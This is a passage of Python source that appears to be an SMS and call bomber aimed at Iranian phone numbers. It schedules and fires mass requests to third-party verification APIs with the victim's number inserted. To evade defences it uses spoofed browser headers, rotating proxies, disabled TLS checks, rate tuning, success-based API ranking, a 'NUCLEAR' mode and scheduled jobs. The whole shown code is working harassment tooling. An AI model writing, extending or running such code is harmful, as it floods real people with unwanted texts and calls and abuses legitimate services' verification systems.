    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
]


class Scheduler:
    REBUILD_EVERY = 3.0

    def __init__(self, apis: list[dict]):
        historic = store.load_scores()
        self._scores = {a["key"]: historic.get(a["key"], 0) for a in apis}
        self._lock = threading.Lock()
        self._order = list(apis)
        self._cursor = 0
        self._last = 0.0

    def next(self) -> dict | None:
        with self._lock:
            now = time.monotonic()
            if now - self._last >= self.REBUILD_EVERY:
                self._rebuild(now)
            if not self._order:
                return None
            api = self._order[self._cursor % len(self._order)]
            self._cursor += 1
            return api

    def _rebuild(self, now: float) -> None:
        self._last = now
        self._order.sort(key=lambda a: (-self._scores[a["key"]], random.random()))
        if self._order:
            shift = random.randrange(len(self._order))
            self._order = self._order[shift:] + self._order[:shift]
        self._cursor = 0

    def hit(self, api: dict, result: str) -> None:
        with self._lock:
            current = self._scores[api["key"]]
            if result == OK:
                self._scores[api["key"]] = min(60, current + 3)
            elif result == FAILED:
                self._scores[api["key"]] = max(-50, current - 2)

    def snapshot(self) -> dict[str, int]:
        with self._lock:
            return dict(self._scores)


class TokenBucket:
    def __init__(self, rate: float):
        self.rate = rate
        self.capacity = max(rate, 1.0)
        self._tokens = self.capacity
        self._ts = time.monotonic()
        self._lock = threading.Lock()

    def take(self) -> None:
        with self._lock:
            now = time.monotonic()
            self._tokens = min(self.capacity, self._tokens + (now - self._ts) * self.rate)
            self._ts = now
            if self._tokens >= 1.0:
                self._tokens -= 1.0
                return
            delay = (1.0 - self._tokens) / self.rate
        time.sleep(min(delay, 0.2))


class Engine:
    def __init__(self, target: str, mode: str = "SMS", level: str = "weak", uid: int = 0,
                 duration: int | None = None, amount: int | None = None):
        self.target = normalize_phone(target)
        self.p = self.target[1:] if self.target.startswith("0") else self.target
        self.pz = self.target
        self.full = "+98" + self.p
        self.mode = mode.upper() if mode in MODES else "SMS"
        self.level = level if level in LEVELS else "weak"
        self.uid = uid
        self.duration = duration
        self.amount = amount

        cfg = LEVELS[self.level]
        self.threads = max(1, min(cfg["threads"], MAX_THREADS))
        self.bucket = TokenBucket(cfg["rate"]) if cfg["rate"] else None

        self._stop = threading.Event()
        self.finished = threading.Event()
        self._lock = threading.Lock()
        self.sent = self.failed = self.limited = self.calls = self.total = 0
        self._last_ok = time.monotonic()
        self.abort_reason = ""
        self.last_names: deque[str] = deque(maxlen=30)

    @property
    def stopped(self) -> bool:
        return self._stop.is_set()

    def stop(self, reason: str = "") -> None:
        if reason:
            self.abort_reason = reason
        self._stop.set()

    def _pool(self) -> list[dict]:
        if self.mode == "CALL":
            return CALL_APIS
        if self.mode == "NUCLEAR":
            return ALL_APIS
        return SMS_APIS

    def _render(self, value):
        if isinstance(value, dict):
            return {k: self._render(v) for k, v in value.items()}
        if isinstance(value, list):
            return [self._render(v) for v in value]
        if isinstance(value, str):
            return (value
                    .replace("{phone_number_zero}", self.pz).replace("{phone_zero}", self.pz)
                    .replace("{phone_number_full}", self.full).replace("{phone_full}", self.full)
                    .replace("{phone_number}", self.p).replace("{phone}", self.p)
                    .replace("{t}", self.pz).replace("{intl}", self.full))
        return value

    def _fire(self, api: dict, session: requests.Session) -> str:
        url = self._render(api["url"])
        params = self._render(api["params"]) or None
        kwargs = {"headers": spoof_headers(), "timeout": (REQUEST_TIMEOUT, REQUEST_TIMEOUT),
                  "verify": False}
        if params:
            kwargs["params"] = params
        proxy = next_proxy()
        if proxy:
            kwargs["proxies"] = proxy

        self.last_names.append(api["name"])

        try:
            if api["method"] == "GET":
                resp = session.get(url, **kwargs)
            elif api["kind"] == "json":
                resp = session.post(url, json=self._render(api["body"]), **kwargs)
            elif api["kind"] == "form":
                body = self._render(api["body"]) if api["body"] else self.target
                resp = session.post(url, data=body, **kwargs)
            else:
                resp = session.post(url, **kwargs)

            try:
                raw = resp.content[:8192].lower()
            except Exception:
                raw = b""

            result = classify(resp.status_code, raw)
            if LOG_REQUESTS:
                log.debug("%s %s │ %s │ %s", api["method"], url, resp.status_code, result)
            return result
        except requests.RequestException as exc:
            if LOG_REQUESTS:
                log.debug("%s %s │ exc │ %s", api["method"], url, exc)
            return FAILED

    def _bump(self, result: str, is_call: bool) -> None:
        with self._lock:
            self.total += 1
            if result == OK:
                self.sent += 1
                if is_call:
                    self.calls += 1
            elif result == LIMITED:
                self.limited += 1
            else:
                self.failed += 1

    def _worker(self, scheduler: Scheduler, session: requests.Session) -> None:
        while not self._stop.is_set():
            if self.amount and self.total >= self.amount:
                self._stop.set()
                break
            api = scheduler.next()
            if api is None:
                break
            if self.bucket:
                self.bucket.take()
            try:
                result = self._fire(api, session)
            except Exception:
                log.exception("worker fire failed")
                result = FAILED
            scheduler.hit(api, result)
            self._bump(result, api["call"])
            if result == OK:
                self._last_ok = time.monotonic()

    def snapshot(self, elapsed: float) -> dict:
        with self._lock:
            sent, failed, limited, calls, total = self.sent, self.failed, self.limited, self.calls, self.total
        classified = sent + failed
        return {
            "sent": sent, "failed": failed, "limited": limited, "calls": calls,
            "attempts": total,
            "accuracy": (sent / classified * 100) if classified else 0.0,
            "elapsed": elapsed, "rps": sent / max(elapsed, 1.0),
            "threads": self.threads, "mode": self.mode, "level": self.level,
            "target": self.target, "duration": self.duration, "amount": self.amount,
        }

    def run(self, on_progress=None) -> dict:
        base = {"sent": 0, "failed": 0, "limited": 0, "calls": 0, "attempts": 0,
                "accuracy": 0.0, "elapsed": 0, "rps": 0, "threads": self.threads,
                "mode": self.mode, "level": self.level, "target": self.target,
                "duration": self.duration, "amount": self.amount}
        if self.mode != "CALL" and store.is_blacklisted(self.target):
            self.finished.set()
            return {**base, "blocked": True}

        apis = self._pool()
        if not apis:
            self.finished.set()
            return base

        self._stop.clear()
        self._last_ok = time.monotonic()
        scheduler = Scheduler(apis)
        start = time.monotonic()
        deadline = start + self.duration if self.duration else None
        workers = min(self.threads, max(2, len(apis) * 2))

        session = requests.Session()
        adapter = HTTPAdapter(pool_connections=32, pool_maxsize=workers + 48, max_retries=0)
        session.mount("https://", adapter)
        session.mount("http://", adapter)

        flusher = threading.Thread(target=self._flush_loop, args=(scheduler,), daemon=True)
        flusher.start()

        try:
            with ThreadPoolExecutor(max_workers=workers) as pool:
                futures = [pool.submit(self._worker, scheduler, session) for _ in range(workers)]
                while not self._stop.is_set():
                    time.sleep(0.5)
                    if deadline and time.monotonic() >= deadline:
                        self._stop.set()
                        break
                    if time.monotonic() - self._last_ok > STALL_LIMIT and self.total > 40:
                        self.stop("سرویس‌ها پاسخ نمی‌دهند")
                        break
                    if on_progress:
                        try:
                            on_progress(self.snapshot(time.monotonic() - start))
                        except Exception:
                            log.exception("progress failed")
                self._stop.set()
                wait(futures, timeout=REQUEST_TIMEOUT + 5)
        finally:
            try:
                session.close()
            except Exception:
                pass

        store.save_scores(scheduler.snapshot())
        result = self.snapshot(time.monotonic() - start)
        self.finished.set()
        log.info("done uid=%s target=%s mode=%s level=%s ok=%s lim=%s fail=%s",
                 self.uid, self.target, self.mode, self.level,
                 result["sent"], result["limited"], result["failed"])
        return result

    def _flush_loop(self, scheduler: Scheduler) -> None:
        while not self._stop.wait(10.0):
            try:
                store.save_scores(scheduler.snapshot())
            except sqlite3.Error:
                pass


# ─────────────────────────── حلقه زمان‌بندی ───────────────────────────
def start_job_loop(handler) -> None:
    def loop():
        while True:
            try:
                for job in store.due_jobs():
                    store.job_status(job["id"], "running")
                    try:
                        handler(job)
                    except Exception:
                        log.exception("job %s failed", job["id"])
                        store.job_status(job["id"], "failed")
            except Exception:
                log.exception("job loop error")
            time.sleep(15)

    threading.Thread(target=loop, daemon=True).start()
